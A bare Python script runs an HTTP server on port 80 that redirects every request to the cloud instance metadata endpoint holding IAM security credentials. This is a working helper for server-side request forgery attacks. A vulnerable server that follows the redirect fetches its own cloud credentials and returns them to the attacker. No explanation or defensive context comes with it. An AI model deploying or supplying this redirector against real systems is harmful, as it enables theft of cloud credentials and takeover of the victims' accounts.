import http.server
class H(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        self.send_response(302)
        self.send_header("Location", "http://169.254.169.254/latest/meta-data/iam/security-credentials/")
        self.end_headers()
http.server.HTTPServer(("0.0.0.0", 80), H).serve_forever()
